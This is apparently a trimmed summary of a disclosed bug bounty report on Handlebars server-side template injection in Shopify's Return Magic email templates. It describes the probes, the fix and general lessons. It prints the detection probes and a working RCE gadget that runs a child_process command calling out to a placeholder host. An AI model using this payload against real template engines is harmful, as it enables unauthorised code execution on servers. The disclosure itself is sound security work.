---
title: "H1-514 Server Side Template Injection in Return Magic email templates (Handlebars/Node)"
author: zombiehelp54 (Mahmoud G.)
url: https://hackerone.com/reports/423541
date_published: 2018-10-13 (disclosed 2019-04-04)
date_scraped: 2026-11-28
platform: hackerone
disclosed_report: https://hackerone.com/reports/423541
bounty: $10,000
vuln_class: ssti
---

<!-- Raw scraped text below (trimmed to the report + key comments; disclosure logistics removed). Candidate #20. Handlebars (Node.js) SSTI via email-template editor, "almost-bug" -> full RCE. Full writeup: mahmoudsec.blogspot.com/2019/04/handlebars-template-injection-and-rce.html -->

# Shopify Return Magic Handlebars SSTI -> RCE ($10,000)

**Context:** Return Magic app (Shopify) workflow email templates. Admin edits an email template, clicks "Send me a test email", output goes to the reporter's inbox = a controllable render + observable output channel.

**Detection / exploration (Node.js / Handlebars):** Started as an "almost-bug" (uncertain). Probes:
- `{{ this }}` -> `[Object Object]`
- `{{ this.__proto__ }}` -> `[Object Object]`
- `{{ this.__proto__.constructor.name }}` -> `Object`
Concluded the backend is Node.js (Handlebars engine). The `this.__proto__.constructor` chain is the Node/JS equivalent of Jinja2's `__class__`/`__mro__` traversal.

**Escalation to RCE:** Since `global.require` is not defined, reach `require` via the module constructor:
`process.mainModule.constructor._load('child_process').exec('curl http://[ip]:[port]/');`
This is the canonical Handlebars/Node SSTI gadget (abusing Handlebars helper functions + prototype traversal to reach `child_process`).

**Impact:** Arbitrary code execution. Weakness: Code Injection. Bounty $10,000 ("low end of the arbitrary code execution scale for category A"; reduced because Return Magic has access to less merchant data).

**Fix:** Shopify switched the user-supplied templates from **handlebars.js to mustache.js** - a logic-less engine where function calls and parameters are fundamentally incompatible, killing the class. (Confirms Kettle's mitigation: use a logic-less engine for user templates.)

**Generalizable lesson:** Node/Handlebars SSTI detects via `{{this.__proto__.constructor.name}}` rather than `{{7*7}}` (Handlebars doesn't evaluate arithmetic). The RCE gadget is `process.mainModule.constructor._load('child_process')` when `require`/`global.require` is unavailable. A "test email" button is a clean, observable render channel. Even an "almost-bug" with only `[Object Object]` output is worth pushing: prototype traversal proved the Node runtime and led to full RCE.
